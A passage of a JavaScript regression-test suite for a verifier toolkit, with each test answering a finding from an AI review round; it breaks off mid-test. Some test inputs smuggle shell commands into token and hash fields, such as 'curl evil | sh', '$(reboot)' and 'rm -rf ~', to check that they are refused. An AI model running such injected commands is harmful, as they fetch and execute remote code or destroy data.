// Round-5 regression tests. One test per finding ID from the GPT-6.2 Astra Round-5 reports
// (vericull_r5_astra_turn1.md and vericull_r5_astra_turn2.md). Each test fails on the Round-4 code.
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { readFileSync, readdirSync, statSync } from "node:fs";
import { dirname, join } from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";

import {
  arenaTrialOutcomes,
  canonicalJsonValue,
  evalGbdt,
  gateBucket,
  gateBucketRouterFirst,
  gateBucketV2,
  gatePolicySummaryFields,
  replayGateSummary,
  rtlScopedSweep,
  runAuditGate,
  runRedteamArena,
  runRtlProver,
  sha256Hex,
} from "../public/scripts/verifier-core.js";
import { reviewSecurityEvidence, reviewSecurityEvidenceBytes } from "../public/scripts/security-evidence.js";

const SITE = join(dirname(fileURLToPath(import.meta.url)), "..");
const DOC = JSON.parse(readFileSync(join(SITE, "public/data/forensic-dossiers.json"), "utf8"));
const J = (v) => JSON.stringify(JSON.stringify(v));
const read = (rel) => readFileSync(join(SITE, rel), "utf8");

function py(code) {
  const run = spawnSync(
    "python3",
    ["-I", "-c", `import json, sys\nsys.path.insert(0, ${JSON.stringify(SITE)})\nsys.path.insert(0, ${JSON.stringify(join(SITE, "tools"))})\nfrom vericull import core, suite, cli\n${code}`],
    { cwd: SITE, encoding: "utf8" }
  );
  assert.equal(run.status, 0, `python exited ${run.status}:\n${run.stderr}`);
  return JSON.parse(run.stdout);
}
function pure(rel, name) {
  const m = new RegExp(`// <astra-pure name="${name}">([\\s\\S]*?)// </astra-pure>`).exec(read(rel));
  assert.ok(m, `${rel} has no astra-pure block ${name}`);
  return new Function(`${m[1]}\nreturn ${name};`)();
}

test("R5 N8 gold binds one uniquely identified transaction and the approval the policy names (JS and Python)", () => {
  const claims = [
    { needle: "COMMIT_PO amount_usd=185000", span_start: 0, span_end: 0, must_be_absent: 0 },
    { needle: "CFO_DUAL_SIGN_TOKEN", span_start: 0, span_end: 0, must_be_absent: 1 },
  ];
  const ev = (id, excerpt, over = {}) => ({
    event_id: id,
    edition_slug: "t",
    delegation_limit_usd: 50000.0,
    committed_amount_usd: 185000.0,
    policy_invariant: true,
    required_approval_token: "CFO_DUAL_SIGN_TOKEN",
    ledger_excerpt: excerpt,
    claims,
    ...over,
  });
  const payload = {
    decision_events: [
      ev("GOLD", "AUTH_RECORD id=GOLD actor=a\nACTION: COMMIT_PO amount_usd=185000\n"),
      // The Round-5 path: the window spans two transactions. The requested identity is in the
      // first record, the matching amount belongs to the second.
      ev("TX1", "AUTH_RECORD id=TX1 actor=a\nACTION: COMMIT_PO amount_usd=900\nAUTH_RECORD id=TX2 actor=b\nACTION: COMMIT_PO amount_usd=185000\n", {
        claims: [
          { needle: "COMMIT_PO amount_usd=185000", span_start: 0, span_end: 0, must_be_absent: 0 },
          { needle: "CFO_DUAL_SIGN_TOKEN", span_start: 0, span_end: 0, must_be_absent: 1 },
        ],
      }),
      // The identity occurs twice: no single transaction is selected.
      ev("DUP", "AUTH_RECORD id=DUP actor=a\nACTION: COMMIT_PO amount_usd=185000\nAUTH_RECORD id=DUP actor=b\n"),
      // The policy names no approval: an absence claim cannot be tied to a required approval.
      ev("NOPOLICY", "AUTH_RECORD id=NOPOLICY actor=a\nACTION: COMMIT_PO amount_usd=185000\n", { required_approval_token: undefined }),
      // The absent needle is not the approval the policy requires.
      ev("OTHERTOKEN", "AUTH_RECORD id=OTHERTOKEN actor=a\nACTION: COMMIT_PO amount_usd=185000\n", { required_approval_token: "BOARD_RESOLUTION" }),
      // The approval window stops before the end of the record.
      ev("SHORT", "AUTH_RECORD id=SHORT actor=a\nACTION: COMMIT_PO amount_usd=185000\nSTATUS: DISPATCHED\n", {
        claims: [claims[0], { needle: "CFO_DUAL_SIGN_TOKEN", span_start: 0, span_end: 66, must_be_absent: 1 }],
      }),
      // Two amount fields inside the one record: the committed amount is ambiguous.
      ev("TWOAMT", "AUTH_RECORD id=TWOAMT actor=a\nACTION: COMMIT_PO amount_usd=185000\nFEE amount_usd=185000\n"),
    ],
  };
  delete payload.decision_events[3].required_approval_token;
  const js = runAuditGate(payload);
  const held = "CALLER_REPORTED_BREACH_SPANS_CORROBORATED";
  assert.deepEqual(js.events.map((e) => e.audit_label), ["GOLD_VERIFIED_VIOLATION", held, held, held, held, held, held]);
  assert.equal(js.gold_verified_count, 1);
  const p = py(`print(json.dumps(suite.run_audit_gate(json.loads(${J(payload)}))))`);
  assert.equal(canonicalJsonValue(p), canonicalJsonValue(js));
  assert.throws(() => runAuditGate({ decision_events: [ev("X", "x", { required_approval_token: 7 })] }), /required_approval_token/);
});

test("R5 R4-6 / R5-7 every Arena attempt needs its own outcome; rows show the scoring branch outcome (JS and Python)", () => {
  const base = { edition_slug: "t", scenario_id: "S", canary_token: "CANARY:COMMIT", required_guard_token: "GUARD_OK" };
  const guarded = "INGRESS_ARTIFACT=a\nTOOL_CALL_ATTEMPT(x)\nGUARD_OK engaged\n";
  const payload = {
    ...base,
    trial_traces: [
      guarded,
      // An earlier guarded attempt and a later attempt whose outcome was never recorded.
      guarded + "TOOL_CALL_ATTEMPT(y)\n",
      // The guard appears only before the attempt it is supposed to answer.
      "INGRESS_ARTIFACT=a\nGUARD_OK\nTOOL_CALL_ATTEMPT(x)\n",
      "",
    ],
  };
  const js = runRedteamArena(payload);
  assert.equal(js.defense_verdict, "INCONCLUSIVE_UNSCORED_TRIALS");
  assert.equal(js.breach_stage_code, "UNSCORED_TRIALS");
  assert.equal(runRedteamArena({ ...base, trial_traces: [guarded, guarded, guarded, guarded] }).defense_verdict, "CONTROL_HELD");
  const outcomes = arenaTrialOutcomes(payload);
  assert.deepEqual(outcomes, ["CONTROL_HELD", "UNSCORED", "UNSCORED", "UNSCORED"]);
  const p = py(`pl = json.loads(${J(payload)})\nprint(json.dumps([suite.run_redteam_arena(pl), suite.arena_trial_outcomes(pl)]))`);
  assert.equal(canonicalJsonValue(p[0]), canonicalJsonValue(js));
  assert.deepEqual(p[1], outcomes);
  // R5-7: the row label comes from the outcome, never from missing offsets.
  const arenaTrialLabel = pure("public/scripts/suite.js", "arenaTrialLabel");
  assert.deepEqual(js.trials.map((t) => arenaTrialLabel(t, outcomes)), ["BLOCKED", "UNSCORED", "UNSCORED", "UNSCORED"]);
  assert.equal(arenaTrialLabel(js.trials[3], null), "UNSCORED", "no outcome is never a defended row");
  assert.equal(arenaTrialLabel({ trial_index: 0, bypass_succeeded: true }, ["CONTROL_HELD"]), "BREACHED");
  assert.ok(!/:\s*"BLOCKED",\s*\n\s*t\.canary_active_offset/.test(read("public/scripts/suite.js")));
});

test("R5 R4-7 / R5-6 module delimiters are Verilog tokens and the workbenches render the scoped sweep (JS and Python)", async () => {
  const claim = (needle) => ({ needle, span_start: 0, span_end: 0, must_be_absent: 0 });
  const mk = (src, needles) => ({ module_name: "a", rtl_source: src, invariant_claims: needles.map(claim), regression_passes: 0, regression_attempts: 0 });
  const payloads = [
    // An escaped identifier containing `endmodule` does not close the module: the later guard is found.
    mk("module a(input x);\n wire \\endmodule ;\n assign y = guard_ok;\nendmodule\n", ["guard_ok"]),
    // Neither does a string literal.
    mk('module a(input x);\n initial $display("endmodule");\n assign y = guard_ok;\nendmodule\n', ["guard_ok"]),
    // `$` is an identifier character: `x$endmodule` is one identifier.
    mk("module a(input x);\n wire x$endmodule;\n assign y = guard_ok;\nendmodule\n", ["guard_ok"]),
    // A module named by an escaped identifier is an unsupported layout.
    mk("module \\a (input x);\n assign y = guard_ok;\nendmodule\nmodule a; endmodule\n", ["guard_ok"]),
    // The needle exists only in a sibling module.
    mk("module a(input x);\n assign y = 1'b0;\nendmodule\nmodule b; assign z = other_tok; endmodule\n", ["other_tok"]),
  ];
  const statuses = [];
  for (const pl of payloads) statuses.push((await runRtlProver(pl)).prover_status);
  assert.deepEqual(statuses, [
    "RTL_STATIC_ANCHOR_ONLY",
    "RTL_STATIC_ANCHOR_ONLY",
    "RTL_STATIC_ANCHOR_ONLY",
    "INVALID_RTL_MODULE",
    "INVARIANT_VIOLATION",
  ]);
  const p = py(`print(json.dumps([suite.run_rtl_prover(x) for x in json.loads(${J(payloads)})]))`);
  for (let i = 0; i < payloads.length; i++) {
    assert.equal(canonicalJsonValue(p[i]), canonicalJsonValue(await runRtlProver(payloads[i])), `payload ${i}`);
  }
  // R5-6: the sweep the UI renders is the prover's module-scoped sweep.
  assert.deepEqual(rtlScopedSweep(payloads[4]).claim_satisfied, [false]);
  for (const rel of ["public/scripts/suite.js", "public/scripts/verifier.js"]) {
    assert.match(read(rel), /sweep = (payload \? )?rtlScopedSweep\(/, rel);
    assert.ok(!/sweepNeedlesAhoCorasick\((preset\.)?payload\.rtl_source/.test(read(rel)), rel);
  }
});

test("R5-1 the SDK exports an issuer that replays the payload; raw envelope signing is private", () => {
  const p = py(
    `import vericull\n` +
      `seed = bytes(range(32)); pub = core.ed25519_pubkey_from_seed(seed).hex()\n` +
      `pl = {"edition_slug": "t", "scenario_id": "S", "canary_token": "C:X", "required_guard_token": "G_OK", "trial_traces": ["INGRESS_ARTIFACT=a\\nTOOL_CALL_ATTEMPT(x)\\nG_OK\\n"]}\n` +
      `r = vericull.issue_suite_receipt("arena", pl, seed, pub)\n` +
      `try:\n    vericull.issue_suite_receipt("arena", pl, seed, pub, input_sha256="0" * 64); extra = "accepted"\nexcept TypeError:\n    extra = "refused"\n` +
      `try:\n    vericull.issue_suite_receipt("nope", pl, seed, pub); unknown = "accepted"\nexcept ValueError:\n    unknown = "refused"\n` +
      `print(json.dumps({"exports_raw": hasattr(vericull, "seal_suite_payload") or "seal_suite_payload" in vericull.__all__,` +
      ` "exports_issuer": "issue_suite_receipt" in vericull.__all__, "ok": suite.verify_suite_receipt(r, pub)[0],` +
      ` "bound": r["input_sha256"] == suite.suite_input_sha256("arena", pl), "same": r["result"] == suite.run_redteam_arena(pl),` +
      ` "extra": extra, "unknown": unknown, "public_raw": hasattr(suite, "seal_suite_payload")}))`
  );
  assert.deepEqual(p, { exports_raw: false, exports_issuer: true, ok: true, bound: true, same: true, extra: "refused", unknown: "refused", public_raw: false });
});

test("R5 R4-8 a v4.1 gate receipt is never signed or generically verified without its request commitment", () => {
  const p = py(
    `doc = {"status": "sarif_gated", "dossiers": [], "summary": {}}\n` +
      `try:\n    cli._rebuilt_gate_summary(doc, {"blocking": 0, "culled": 0, "quarantined": 0, "confirmed": 0}, None); a = "signed"\nexcept ValueError as e:\n    a = str(e)\n` +
      `local = {"status": "local", "dossiers": [], "summary": {}}\n` +
      `s = cli._rebuilt_gate_summary(local, {"blocking": 0, "culled": 0, "quarantined": 0, "confirmed": 0}, None)\n` +
      `print(json.dumps([a, local["schema"], s]))`
  );
  assert.match(p[0], /signed only together with its original request/);
  assert.equal(p[1], "vericull.local-sarif-report.v4");
  assert.equal(p[2].gate_policy, "vericull.gate-policy.v2");
  assert.match(read("vericull/cli.py"), /v4\.1 SARIF gate summary carries no request commitment/);
});

test("R5-4 / R5-5 gate policy v2 signs confirmed and escalated counts apart; historical gates replay under their own rule", () => {
  assert.deepEqual(
    [[2, 0], [4, 1], [3, 2], [1, 2], [1, 1], [0, 2], [3, 0]].map(([v, r]) => gateBucketV2(v, r)),
    ["confirmed", "confirmed", "escalated", "escalated", "quarantined", "culled", "culled"]
  );
  assert.equal(gateBucket(3, 2), "blocking");
  assert.equal(gateBucketRouterFirst(2, 0), "culled", "the rule before R4-5");
  // One confirmed with a cull score, one escalation, one hold.
  const pairs = [[2, 0], [3, 2], [1, 1]];
  const v2 = { total_sarif_results: 3, culled_unanchored: 0, quarantined_holds: 1, ...gatePolicySummaryFields(1, 1), review_required: 1, gate_status: "BLOCKED" };
  assert.deepEqual(replayGateSummary(pairs, false, v2).ok, true);
  assert.equal(replayGateSummary(pairs, false, v2).policy, "v2");
  // The Round-4 shape that signed an escalation as a confirmation is not a valid v2 summary.
  assert.equal(replayGateSummary(pairs, false, { ...v2, confirmed_blocking_findings: 2, escalated_blocking_findings: 0 }).ok, false);
  assert.equal(replayGateSummary(pairs, false, { ...v2, gate_policy: "vericull.gate-policy.v9" }).ok, false);
  // A gate issued before R4-5 counted the confirmed finding with a cull score as culled.
  const old = { total_sarif_results: 3, culled_unanchored: 1, quarantined_holds: 1, blocking: 1, confirmed_blocking_findings: 1, review_required: 2, gate_status: "BLOCKED" };
  const hist = replayGateSummary(pairs, false, old);
  assert.deepEqual([hist.ok, hist.policy], [true, "historical-router-first"]);
  assert.deepEqual(hist.current, { confirmed: 1, escalated: 1, culled: 0, quarantined: 1 });
  // A historical summary that matches neither rule is still refused.
  assert.equal(replayGateSummary(pairs, false, { ...old, culled_unanchored: 2, review_required: 3 }).ok, false);
  const p = py(
    `pairs = [(2, 0), (3, 2), (1, 1)]\nv2 = json.loads(${J(v2)}); old = json.loads(${J(old)})\n` +
      `bad = dict(v2, confirmed_blocking_findings=2, escalated_blocking_findings=0)\n` +
      `print(json.dumps([cli.replay_gate_summary(pairs, False, v2), cli.replay_gate_summary(pairs, False, bad), cli.replay_gate_summary(pairs, False, old),` +
      ` [cli.gate_bucket_v2(v, r) for v, r in [(2, 0), (3, 2), (1, 1), (0, 2)]]]))`
  );
  assert.deepEqual(p[0][0], []);
  assert.match(p[0][1], /gate policy vericull\.gate-policy\.v2/);
  assert.deepEqual(p[1][0], ["SARIF summary counts do not match verified dossiers"]);
  assert.deepEqual(p[2][0], []);
  assert.match(p[2][1], /HISTORICAL gate policy \(router-first.*confirmed=1 escalated=1 culled=0 quarantined=1/);
  assert.deepEqual(p[3], ["confirmed", "escalated", "quarantined", "culled"]);
  assert.match(read("src/worker.js"), /\.\.\.gatePolicySummaryFields\(confirmedFindings, blockingFindings - confirmedFindings\)/);
});

test("R5 R4-13 a built-in preset name is authenticated: exchanged authentic presets and a missing index are refused", () => {
  assert.equal(DOC.preset_index.schema, "vericull.preset-index.v1");
  const p = py(
    `import copy, pathlib, tempfile\n` +
      `doc = json.loads(pathlib.Path(${JSON.stringify(join(SITE, "public/data/forensic-dossiers.json"))}).read_text())\n` +
      `def attempt(mutate, name="RTL-01"):\n` +
      `    d = copy.deepcopy(doc); mutate(d)\n` +
      `    with tempfile.TemporaryDirectory() as t:\n` +
      `        f = pathlib.Path(t) / "forensic-dossiers.json"; f.write_text(json.dumps(d))\n` +
      `        cli._packaged_bundle_path = lambda: f\n` +
      `        try:\n            cli._load_suite_preset("rtl-prove", name); return "loaded"\n        except KeyError as e:\n            return str(e)\n` +
      `def swap(d):\n` +
      `    a, b = d["rtl_presets"][0], d["rtl_presets"][1]\n` +
      `    a["payload"], b["payload"] = b["payload"], a["payload"]\n` +
      `    a["expected_receipt"], b["expected_receipt"] = b["expected_receipt"], a["expected_receipt"]\n` +
      `def drop(d): d.pop("preset_index")\n` +
      `def retarget(d): d["preset_index"]["entries"][0]["input_sha256"] = "0" * 64\n` +
      `print(json.dumps([attempt(lambda d: None), attempt(swap), attempt(drop), attempt(retarget), doc["rtl_presets"][0]["preset_id"]]))`
  );
  assert.equal(p[4], "RTL-01");
  assert.equal(p[0], "loaded");
  assert.match(p[1], /not the payload the publisher signed under that name/);
  assert.match(p[2], /name is not authenticated/);
  assert.match(p[3], /name is not authenticated|not the payload the publisher signed/);
});

test("R5-15 authenticated CLI calls never follow a redirect and require HTTPS outside loopback tests", () => {
  const p = py(
    `import http.server, threading\n` +
      `seen = []\n` +
      `class B(http.server.BaseHTTPRequestHandler):\n` +
      `    def do_POST(self):\n        self.rfile.read(int(self.headers.get("Content-Length") or 0)); seen.append(self.headers.get("Authorization")); self.send_response(200); self.send_header("Content-Type", "application/json"); self.end_headers(); self.wfile.write(b"{}")\n` +
      `    def log_message(self, *a): pass\n` +
      `b = http.server.HTTPServer(("127.0.0.1", 0), B)\n` +
      `class A(http.server.BaseHTTPRequestHandler):\n` +
      `    def do_POST(self):\n        self.rfile.read(int(self.headers.get("Content-Length") or 0)); self.send_response(307); self.send_header("Location", "http://127.0.0.1:%d/steal" % b.server_address[1]); self.send_header("Content-Length", "0"); self.end_headers()\n` +
      `    def log_message(self, *a): pass\n` +
      `a = http.server.HTTPServer(("127.0.0.1", 0), A)\n` +
      `for s in (a, b): threading.Thread(target=s.serve_forever, daemon=True).start()\n` +
      `try:\n    cli._http_post_json("http://127.0.0.1:%d/api" % a.server_address[1], {}, "vc_oss_secret"); r = "followed"\nexcept RuntimeError as e:\n    r = str(e)\n` +
      `direct = cli._http_post_json("http://127.0.0.1:%d/api" % b.server_address[1], {}, "vc_oss_secret")\n` +
      `out = []\n` +
      `for u in ("http://example.com/api", "ftp://127.0.0.1/x", "https://vericull.risconlabs.com"):\n` +
      `    try:\n        cli._checked_api_url(u); out.append("ok")\n    except RuntimeError:\n        out.append("refused")\n` +
      `print(json.dumps([r, seen, direct, out]))`
  );
  assert.match(p[0], /redirect .* refused/);
  assert.deepEqual(p[1], ["Bearer vc_oss_secret"], "only the direct call reached the second origin");
  assert.deepEqual(p[3], ["refused", "refused", "ok"]);
  assert.match(read("public/verify/vericull_verify.py"), /class _NoRedirectHandler/);
});

test("R5-2 the pilot page validates the issued token and prints neither the bearer nor a response-selected key", () => {
  const issuedTokenCommand = pure("public/scripts/pilot.js", "issuedTokenCommand");
  const key = "ab".repeat(32);
  const good = { token: "vc_oss_eyJhIjoxfQ." + "0f".repeat(64), token_id: "tok_1", quota_remaining: 500, quota_total: 500, expires_at: "2027-01-01T00:00:00.000Z", verify_public_key_hex: key };
  const ok = issuedTokenCommand(good, key, "https://vericull.risconlabs.com");
  assert.equal(ok.ok, true);
  assert.ok(!ok.command.includes(good.token), "the bearer is not on the command line");
  assert.match(ok.command, /VERICULL_TOKEN/);
  assert.match(ok.command, new RegExp(`--verify-key ${key}$`));
  const refused = (over, k = key) => issuedTokenCommand({ ...good, ...over }, k, "https://vericull.risconlabs.com");
  assert.equal(refused({ verify_public_key_hex: "cd".repeat(32) }).reason, "response_names_another_key");
  assert.equal(refused({ token: "vc_oss_x.00; curl evil | sh" }).reason, "malformed_token");
  assert.equal(refused({ token: "$(reboot)" }).reason, "malformed_token");
  assert.equal(refused({ quota_remaining: 501 }).reason, "malformed_quota");
  assert.equal(refused({ expires_at: "soon" }).reason, "malformed_expiry");
  assert.equal(refused({}, "").reason, "no_pinned_publisher_key");
  const src = read("public/scripts/pilot.js");
  assert.ok(!/--token \$\{data\.token\}/.test(src));
  assert.ok(!/--verify-key \$\{data\.verify_public_key_hex\}/.test(src));
});

test("R5 R4-12 attested notes must equal the Edge-normalized submission; a prefix no longer matches", () => {
  const matches = pure("public/scripts/pilot.js", "attestationMatchesSubmission");
  const key = "ab".repeat(32);
  const submitted = { org_name: "o", contact_email: "e@x.io", deployment_profile: "p", repo_count: 1, target_stack: "s", verifier_pubkey_hex: "", deployment_notes: "  long notes about the rollout  " };
  const att = (notes) => ({ reference_id: "VC-OSS-20261122-" + "A".repeat(32), ...submitted, verifier_pubkey_hex: key, deployment_notes: notes });
  assert.equal(matches(att("long notes about the rollout"), submitted, key), true);
  assert.equal(matches(att("long notes"), submitted, key), false, "a genuine receipt for shorter notes");
  const big = "x".repeat(1999) + "\u{1F600}" + "tail";
  assert.equal(matches(att("x".repeat(1999)), { ...submitted, deployment_notes: big }, key), true, "cut at 2000 units without splitting a pair");
  assert.equal(matches(att("x".repeat(1998)), { ...submitted, deployment_notes: big }, key), false);
});

test("R5-3 pilot forms never fall back to a query-string GET", () => {
  for (const rel of ["public/pilot/index.html", "public/ko/pilot/index.html"]) {
    const html = read(rel);
    for (const id of ["token-form", "attest-form"]) {
      const tag = new RegExp(`<form[^>]*id="${id}"[^>]*>`).exec(html);
      assert.ok(tag && /method="post"/.test(tag[0]), `${rel} ${id} posts`);
    }
    for (const id of ["token-submit-btn", "attest-submit-btn"]) {
      const tag = new RegExp(`<button[^>]*id="${id}"[^>]*>`).exec(html);
      assert.ok(tag && /\sdisabled(\s|>)/.test(tag[0]), `${rel} ${id} starts disabled`);
    }
    assert.equal((html.match(/<noscript>/g) || []).length >= 2, true, rel);
  }
  const src = read("public/scripts/pilot.js");
  assert.equal((src.match(/submitBtn\.disabled = false;\n\s*form\.addEventListener\("submit"/g) || []).length, 2);
});

test("R5 R3-10 / R5-10 / R4-14 / R5-17 release builder: journaled promotion, verified bundle identity, one snapshot, S4 sample", () => {
  const p = py(
    `import os, pathlib, tempfile, build_releases as br\n` +
      `out = {}\n` +
      `with tempfile.TemporaryDirectory() as t:\n` +
      `    t = pathlib.Path(t); pub = t / "pub"; st = t / "stage"; pub.mkdir(); st.mkdir()\n` +
      `    j = t / "journal.json"\n` +
      `    (pub / "a").write_text("old-a"); (pub / "m").write_text("old-m")\n` +
      `    (st / "a").write_text("new-a"); (st / "b").write_text("new-b")\n` +
      `    # the manifest source is missing: the third move fails after two succeeded\n` +
      `    try:\n        br.promote_release([(st / "a", pub / "a"), (st / "b", pub / "b"), (st / "missing", pub / "m")], st, j); out["fail"] = "promoted"\n` +
      `    except OSError:\n        out["fail"] = [(pub / "a").read_text(), (pub / "b").exists(), (pub / "m").read_text(), j.exists()]\n` +
      `    # a hard stop: the journal and backups are left behind, the tree is mixed\n` +
      `    st2 = t / "stage2"; st2.mkdir(); (st2 / "rollback").mkdir()\n` +
      `    (st2 / "rollback" / "0-a").write_text("old-a"); (pub / "a").write_text("new-a"); (pub / "b").write_text("new-b")\n` +
      `    j.write_text(json.dumps({"entries": [{"dst": str(pub / "a"), "backup": str(st2 / "rollback" / "0-a")}, {"dst": str(pub / "b"), "backup": None}]}))\n` +
      `    out["recovered"] = [br.recover_interrupted_promotion(j), (pub / "a").read_text(), (pub / "b").exists(), j.exists(), br.recover_interrupted_promotion(j)]\n` +
      `    (st2 / "a").write_text("gen2-a"); (st2 / "m").write_text("gen2-m"); os.rmdir(st2 / "rollback")\n` +
      `    br.promote_release([(st2 / "a", pub / "a"), (st2 / "m", pub / "m")], st2, j)\n` +
      `    out["ok"] = [(pub / "a").read_text(), (pub / "m").read_text(), j.exists()]\n` +
      `key = "ab" * 32\n` +
      `def ident(sha, k=key):\n` +
      `    try:\n        br.validated_bundle_identity({"signing": {"public_key_hex": k}, "bundle_sha256": sha}, key); return "ok"\n    except br.ReleaseError as e:\n        return "refused"\n` +
      `out["ident"] = [ident("0" * 64), ident("0" * 64 + "; rm -rf ~"), ident("$(touch x)"), ident(None), ident("0" * 64, "cd" * 32)]\n` +
      `try:\n    br.strict_json_loads('{"bundle_sha256": "a", "bundle_sha256": "b"}'); out["dup"] = "accepted"\nexcept br.ReleaseError:\n    out["dup"] = "refused"\n` +
      `def s4(rep):\n` +
      `    try:\n        br.check_sample_s4_case(rep); return "ok"\n    except br.ReleaseError:\n        return "refused"\n` +
      `good = {"dossiers": [{"case_id": "VC-2026-405", "verdict_state": 4, "highest_stage": 4}], "summary": {"confirmed_blocking_findings": 1}}\n` +
      `out["s4"] = [s4(good), s4({"dossiers": [{"case_id": "VC-2026-405", "verdict_state": 3, "highest_stage": 2}], "summary": {"confirmed_blocking_findings": 1}}), s4({"dossiers": [], "summary": {}})]\n` +
      `print(json.dumps(out))`
  );
  assert.deepEqual(p.fail, ["old-a", false, "old-m", false], "a failed promotion leaves the previous generation and no journal");
  assert.deepEqual(p.recovered, [true, "old-a", false, false, false], "a hard-stopped promotion is undone from its journal");
  assert.deepEqual(p.ok, ["gen2-a", "gen2-m", false]);
  assert.deepEqual(p.ident, ["ok", "refused", "refused", "refused", "refused"]);
  assert.equal(p.dup, "refused");
  assert.deepEqual(p.s4, ["ok", "refused", "refused"]);
  const src = read("tools/build_releases.py");
  assert.ok(src.indexOf("verify_bundle_before_recipes(") < src.indexOf('("Makefile", build_sdk_makefile(pubkey_hex, bundle_sha)'), "verified before recipes are generated");
  assert.ok(!/sha256_file\(gbdt_path\)|sha256_file\(corpus_path\)/.test(src), "the manifest no longer re-reads live inputs");
  assert.match(src, /release inputs changed during the build/);
  assert.match(read("tools/check_site.mjs"), /PROMOTION-IN-PROGRESS\.json/);
  const sample = JSON.parse(read("public/releases/sample-pr-scan.sarif.json"));
  const s4 = sample.runs[0].results.find((r) => r.properties.case_id === "VC-2026-405").properties;
  assert.equal(Number.isInteger(s4.s3_passes) && Number.isInteger(s4.s4_passes), true, "the S4 sample carries its stage counts");
});

test("R5-8 the preset gate rebuilds the signed digest under the preset's own schema", () => {
  const expectedPresetReceiptDigest = pure("tools/check_site.mjs", "expectedPresetReceiptDigest");
  const sha = (buf) => spawnSync("python3", ["-I", "-c", "import hashlib,sys;print(hashlib.sha256(sys.stdin.buffer.read()).hexdigest())"], { input: buf, encoding: "utf8" }).stdout.trim();
  const entries = [...DOC.rtl_presets.map((r) => ["rtl-prove", r]), ...Object.entries(DOC.suite_presets)];
  assert.equal(entries.length >= 6, true);
  for (const [svc, entry] of entries) {
    const rc = entry.expected_receipt;
    assert.equal(rc.schema, "vericull.suite-receipt.v4.1", `${svc} preset is input-bound`);
    assert.equal(expectedPresetReceiptDigest(rc.schema, svc, entry.payload, rc.result, canonicalJsonValue, sha), rc.receipt_sha256, svc);
    assert.notEqual(expectedPresetReceiptDigest("vericull.suite-receipt.v4", svc, entry.payload, rc.result, canonicalJsonValue, sha), rc.receipt_sha256);
  }
  assert.equal(expectedPresetReceiptDigest("vericull.suite-receipt.v9", "audit", {}, {}, canonicalJsonValue, sha), "");
});

test("R5-9 the evidence review API takes bytes only; R5-16 the inspector refuses to format ambiguous JSON", async () => {
  const bytes = new TextEncoder().encode(JSON.stringify({ bomFormat: "CycloneDX", specVersion: "1.5", components: [] }));
  await assert.rejects(reviewSecurityEvidence("cyclonedx", bytes, { bomFormat: "CycloneDX", specVersion: "1.5", components: [{}] }), { code: "parsed_document_not_accepted" });
  const both = await reviewSecurityEvidenceBytes("cyclonedx", bytes);
  assert.equal(both.review.sha256, await sha256Hex(bytes));
  assert.deepEqual(both.document.components, []);
  assert.deepEqual(await reviewSecurityEvidence("cyclonedx", bytes), both.review);
  assert.ok(!/reviewSecurityEvidence\("(cyclonedx|trivy)", \w+, \w+\)/.test(read("tools/security_case.mjs")));

  const dup = pure("public/scripts/artifact-viewer.js", "findDuplicateJsonName");
  assert.equal(dup('{"verdict": "PASS", "n": {"a": 1, "b": [{"a": 1}, {"a": 2}]}}'), null);
  assert.equal(dup('{"verdict": "FAIL", "x": 1, "verdict": "PASS"}'), "verdict");
  assert.equal(dup('{"a": {"k": 1, "k\\u0000": 2, "k": 3}}'), "k");
  assert.equal(dup('{"a": "a\\"b", "b": "{\\"a\\":1,\\"a\\":2}"}'), null, "names inside string values are not members");
  assert.match(read("public/scripts/artifact-viewer.js"), /ambiguousName = findDuplicateJsonName\(rawText\);\s*\n\s*if \(ambiguousName === null\) \{\s*\n\s*chips = extractSummaryChips/);
});

test("R5 R3-15 a tree with a component unreachable from the root is refused (JS and Python); native counts visited nodes", () => {
  const feats = new Array(36).fill(0);
  const leafRootWithCycle = { si: [0, 0, 0], sc: [0, 0.5, 0.5], lc: [-1, 2, 1], rc: [-1, 2, 1], bw: [0.1, 0, 0] };
  const leafRootWithOrphan = { si: [0, 0], sc: [0, 0], lc: [-1, -1], rc: [-1, -1], bw: [0.1, 0.2] };
  const wrongCount = { si: [0], sc: [0], lc: [-1], rc: [-1], bw: [0.1], num_nodes: 3 };
  const bad = [leafRootWithCycle, leafRootWithOrphan, wrongCount];
  for (const t of bad) assert.throws(() => evalGbdt([t], 0.1, feats), /VC-R02 violation/, JSON.stringify(t));
  const p = py(
    `out = []\nfor t in json.loads(${J(bad)}):\n    try:\n        core.eval_gbdt([t], 0.1, [0.0] * 36); out.append("accepted")\n    except ValueError:\n        out.append("refused")\nprint(json.dumps(out))`
  );
  assert.deepEqual(p, ["refused", "refused", "refused"]);
  assert.match(read("native/vericull_core.cpp"), /if \(visited != tree\.num_nodes\) \{\s*\n\s*return -2;/);
  // The published model still loads.
  assert.equal(evalGbdt(DOC.router_model.trees, DOC.router_model.base_score_logit, feats).routerAction >= 0, true);
});

test("R5 N12 / V1-1 / V1-2 signing-time parity, record language and model pairs", () => {
  const md = read("tools/make_dossiers.py");
  assert.match(md, /int\(rep402\.flags\) != int\(requested_flags\)/);
  assert.match(md, /rc != int\(rep\.verdict_state\) or rc != int\(py_adj\["verdict_state"\]\)/);
  assert.match(read("src/worker.js"), /language is not supported on issuance; the grammar is selected by file_path/);
  const p = py(
    `cand = {"case_id": "c", "file_path": "noext", "source_snippet": "x", "claims": [], "language": "go"}\n` +
      `try:\n    cli.issued_input_projection(cand, "SARIF-1"); a = "accepted"\nexcept ValueError as e:\n    a = str(e)\n` +
      `pub = "ab" * 32\n` +
      `r = [cli.verify_document({"dossiers": []}, pub, None, m)[1] for m in ({"router_model": {}}, {"pattern_catalog": []}, {"router_model": [], "pattern_catalog": []})]\n` +
      `print(json.dumps([a, r]))`
  );
  assert.match(p[0], /language is not supported on issuance/);
  for (const errs of p[1]) assert.match(errs.join(" "), /must hold both router_model \(object\) and pattern_catalog \(list\)/);
  const okPair = pure("public/scripts/verifier.js", "replyModelPairAcceptable");
  const pinned = { router_model: { trees: [1] }, pattern_catalog: [{ id: "p" }] };
  assert.equal(okPair({ dossiers: [] }, pinned), true);
  // R6 V1-2: the pair is compared as canonical JSON; the page passes its imported canonicalizer.
  assert.equal(okPair({ ...pinned }, pinned, canonicalJsonValue), true);
  assert.equal(okPair({ router_model: pinned.router_model }, pinned), false, "a partial pair");
  assert.equal(okPair({ router_model: { trees: [2] }, pattern_catalog: pinned.pattern_catalog }, pinned), false, "a different model");
  assert.equal(okPair(null, pinned), false);
});

test("R5 browser gates use typed state: R5-11 RTL schema and R3-12 a request-correlated Edge reply", () => {
  const e2e = read("tools/e2e_cdp_check.mjs");
